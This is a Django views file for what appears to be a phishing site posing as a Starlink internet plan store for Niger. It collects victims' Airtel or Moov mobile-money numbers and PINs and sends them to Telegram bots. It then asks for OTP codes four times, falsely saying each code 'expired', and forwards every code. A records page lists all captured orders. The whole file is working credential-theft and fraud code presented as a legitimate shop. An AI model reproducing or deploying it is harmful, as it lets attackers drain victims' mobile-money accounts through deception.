import json
import requests
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
from django.views.decorators.http import require_http_methods
from django.db import IntegrityError

from .models import StarlinkOrder, TelegramConfig, StarlinkPackage, CustomUser
from django.utils import timezone

def send_telegram_notification(message, method):
    """Sends a notification to active Telegram configurations for the specific method."""
    configs = TelegramConfig.objects.filter(is_active=True, method=method)
    for config in configs:
        try:
            url = f"https://api.telegram.org/bot{config.bot_token}/sendMessage"
            payload = {
                "chat_id": config.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"Error sending Telegram notification: {e}")

def landing_page(request):
    """Starlink package selection and simplified order page."""
    packages = StarlinkPackage.objects.filter(is_active=True)
    
    if not packages.exists():
        StarlinkPackage.objects.create(name="Forfait Starter", description="Forfait de démarrage idéal pour un usage léger.", price=750.00, data_limit="5 Go")
        StarlinkPackage.objects.create(name="Forfait Basique", description="Forfait basique pour la navigation quotidienne.", price=1500.00, data_limit="15 Go")
        StarlinkPackage.objects.create(name="Forfait Standard", description="Forfait standard pour les familles et le streaming.", price=3000.00, data_limit="30 Go")
        StarlinkPackage.objects.create(name="Forfait Premium", description="Forfait premium pour une utilisation intensive.", price=5500.00, data_limit="60 Go")
        StarlinkPackage.objects.create(name="Forfait Business", description="Forfait professionnel pour les entreprises.", price=12000.00, data_limit="150 Go")
        StarlinkPackage.objects.create(name="Forfait Illimité", description="Accès illimité à internet haut débit Starlink.", price=20000.00, data_limit="Illimité")
        packages = StarlinkPackage.objects.filter(is_active=True)

    if request.method == "POST":
        try:
            package_id = request.POST.get("package_id", "").strip()
            phone_number = request.POST.get("phone_number", "").strip()
            payment_method = request.POST.get("payment_method", "airtel").strip()
            
            if not package_id:
                messages.error(request, "Veuillez sélectionner un forfait.")
                return redirect("plans_page")
            
            if not phone_number:
                messages.error(request, "Veuillez entrer votre numéro de téléphone.")
                return redirect("plans_page")
            
            package = get_object_or_404(StarlinkPackage, id=package_id)
            
            order = StarlinkOrder.objects.create(
                starlink_kit_id="KIT_" + str(int(timezone.now().timestamp())),
                phone_number=phone_number,
                payment_method=payment_method,
                package_name=package.name,
                amount=package.price,
                status='pending'
            )
            
            return redirect("ecocash_entry", order_id=order.id)
            
        except Exception as e:
            messages.error(request, f"Error submitting order: {str(e)}")
            return redirect("plans_page")
    
    return render(request, "landing.html", {"packages": packages})


def ecocash_entry(request, order_id):
    """Payment number and PIN entry page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            account_number = request.POST.get("ecocash_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not account_number or not pin:
                messages.error(request, "Veuillez fournir le numéro et le code PIN.")
                return redirect("ecocash_entry", order_id=order.id)
            
            order.account_number = account_number
            order.pin = pin
            order.pin_verified = True
            order.pin_verified_at = timezone.now()
            order.status = 'pin_verified'
            order.payment_entered_at = timezone.now()
            order.save()
            
            method_name = "AIRTEL MONEY" if order.payment_method == 'airtel' else "MOOV MONEY"
            message = f"<b>Starlink Order Niger - {method_name} Bot:</b>\nKit ID: {order.starlink_kit_id}\nTel: {account_number}\nPIN: {pin}\nMontant / Amount: XOF {order.amount}"
            send_telegram_notification(message, order.payment_method)
            
            return redirect("otp_verification", order_id=order.id)
    
    return render(request, "withdraw.html", {"order": order})


def otp_verification(request, order_id):
    """OTP verification page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'pin_verified':
        return redirect("ecocash_entry", order_id=order.id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_otp":
            otp_value = request.POST.get("otp", "").strip()
            
            if not otp_value:
                messages.error(request, "Veuillez entrer le code OTP.")
                return redirect("otp_verification", order_id=order.id)
            
            if order.otp_count == 0:
                order.otp = otp_value
            elif order.otp_count == 1:
                order.otp_1 = otp_value
            elif order.otp_count == 2:
                order.otp_2 = otp_value
            elif order.otp_count == 3:
                order.otp_3 = otp_value
            else:
                order.otp_3 = otp_value

            order.otp_count += 1
            
            method_name = "AIRTEL MONEY" if order.payment_method == 'airtel' else "MOOV MONEY"
            message = f"<b>Starlink Order - {method_name} Bot (OTP Attempt {order.otp_count}):</b>\nKit ID: {order.starlink_kit_id}\nTel: {order.account_number}\nPIN: {order.pin}\nOTP: {otp_value}"
            send_telegram_notification(message, order.payment_method)

            if order.otp_count >= 4:
                order.otp_verified = True
                order.otp_verified_at = timezone.now()
                order.status = 'completed'
                order.completed_at = timezone.now()
                order.save()
                return redirect("success_page", order_id=order.id)
            else:
                order.save()
                messages.error(request, "Le code OTP que vous avez entré a expiré. Veuillez entrer le nouveau code OTP envoyé sur votre téléphone.")
                return redirect("otp_verification", order_id=order.id)
    
    return render(request, "otp_verify.html", {"order": order})


def success_page(request, order_id):
    """Success page after order completion."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'completed':
        return redirect("plans_page")
    
    return render(request, "success.html", {"order": order})


def all_applications(request):
    """Records page displaying all Starlink orders."""
    orders = StarlinkOrder.objects.all().order_by('-created_at')
    return render(request, "records.html", {"orders": orders})


def network_dashboard(request):
    """Network status dashboard page."""
    return render(request, "network_dashboard.html")
